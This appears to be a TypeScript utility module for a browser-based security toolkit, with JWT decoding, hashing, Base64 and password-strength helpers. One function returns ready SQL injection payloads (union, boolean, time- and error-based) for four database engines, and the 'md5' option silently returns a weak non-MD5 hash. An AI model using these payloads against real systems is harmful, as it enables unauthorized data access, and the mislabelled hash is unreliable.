import { clsx, type ClassValue } from "clsx"
import { twMerge } from "tailwind-merge"

export function cn(...inputs: ClassValue[]) {
  return twMerge(clsx(inputs))
}

export function decodeJWT(token: string) {
  try {
    // Browser-compatible JWT decoding
    const parts = token.split('.');
    if (parts.length !== 3) {
      throw new Error("Invalid JWT token format");
    }

    const header = JSON.parse(atob(parts[0].replace(/-/g, '+').replace(/_/g, '/')));
    const payload = JSON.parse(atob(parts[1].replace(/-/g, '+').replace(/_/g, '/')));
    const signature = parts[2];

    return {
      header,
      payload,
      signature
    };
  } catch (error) {
    throw new Error("Failed to decode JWT token");
  }
}

export async function generateHash(input: string, algorithm: string) {
  try {
    // Browser-compatible hashing using Web Crypto API
    const encoder = new TextEncoder();
    const data = encoder.encode(input);
    
    let hashAlgorithm: string;
    switch (algorithm.toLowerCase()) {
      case 'md5':
        // MD5 is not supported by Web Crypto API, fallback to a simple hash
        return await simpleHash(input, 'MD5');
      case 'sha1':
        hashAlgorithm = 'SHA-1';
        break;
      case 'sha256':
        hashAlgorithm = 'SHA-256';
        break;
      case 'sha512':
        hashAlgorithm = 'SHA-512';
        break;
      default:
        throw new Error("Unsupported hash algorithm");
    }

    const hashBuffer = await crypto.subtle.digest(hashAlgorithm, data);
    const hashArray = Array.from(new Uint8Array(hashBuffer));
    return hashArray.map(b => b.toString(16).padStart(2, '0')).join('');
  } catch (error) {
    throw new Error("Failed to generate hash");
  }
}

// Simple hash function for MD5 fallback (not cryptographically secure, for demo only)
async function simpleHash(str: string, algorithm: string): Promise<string> {
  let hash = 0;
  for (let i = 0; i < str.length; i++) {
    const char = str.charCodeAt(i);
    hash = ((hash << 5) - hash) + char;
    hash = hash & hash; // Convert to 32-bit integer
  }
  return Math.abs(hash).toString(16).padStart(8, '0') + algorithm.toLowerCase();
}

export function encodeBase64(input: string) {
  try {
    return btoa(input);
  } catch (error) {
    throw new Error("Failed to encode Base64");
  }
}

export function decodeBase64(input: string) {
  try {
    return atob(input);
  } catch (error) {
    throw new Error("Failed to decode Base64");
  }
}

export function checkPasswordStrength(password: string) {
  const checks = {
    length: password.length >= 12,
    uppercase: /[A-Z]/.test(password),
    lowercase: /[a-z]/.test(password),
    numbers: /\d/.test(password),
    special: /[!@#$%^&*(),.?":{}|<>]/.test(password)
  };

  const score = Object.values(checks).filter(Boolean).length;
  let strength = "Very Weak";
  
  if (score >= 4) strength = "Strong";
  else if (score >= 3) strength = "Medium";
  else if (score >= 2) strength = "Weak";

  return {
    strength,
    score: (score / 5) * 100,
    checks
  };
}

export function generateSQLiPayload(dbType: string, attackType: string) {
  const payloads = {
    mysql: {
      "union-based": "' UNION SELECT 1,2,3,4,user(),database(),version()--",
      "boolean-based": "' AND 1=1--",
      "time-based": "' AND sleep(5)--",
      "error-based": "' AND extractvalue(1,concat(0x7e,version(),0x7e))--"
    },
    postgresql: {
      "union-based": "' UNION SELECT 1,2,3,4,user,current_database(),version()--",
      "boolean-based": "' AND 1=1--",
      "time-based": "' AND pg_sleep(5)--",
      "error-based": "' AND cast(version() as int)--"
    },
    mssql: {
      "union-based": "' UNION SELECT 1,2,3,4,user_name(),db_name(),@@version--",
      "boolean-based": "' AND 1=1--",
      "time-based": "' WAITFOR DELAY '00:00:05'--",
      "error-based": "' AND 1=convert(int,@@version)--"
    },
    oracle: {
      "union-based": "' UNION SELECT 1,2,3,4,user,sys_context('userenv','db_name'),banner FROM v$version--",
      "boolean-based": "' AND 1=1--",
      "time-based": "' AND dbms_lock.sleep(5)=1--",
      "error-based": "' AND ctxsys.drithsx.sn(user,(select banner from v$version where rownum=1))=1--"
    }
  };

  return payloads[dbType as keyof typeof payloads]?.[attackType as keyof typeof payloads["mysql"]] || 
         "Invalid database type or attack type";
}

export function formatDate(dateString: string) {
  return new Date(dateString).toLocaleDateString("en-US", {
    year: "numeric",
    month: "short",
    day: "numeric"
  });
}

export function generateId() {
  return Math.random().toString(36).substr(2, 9);
}
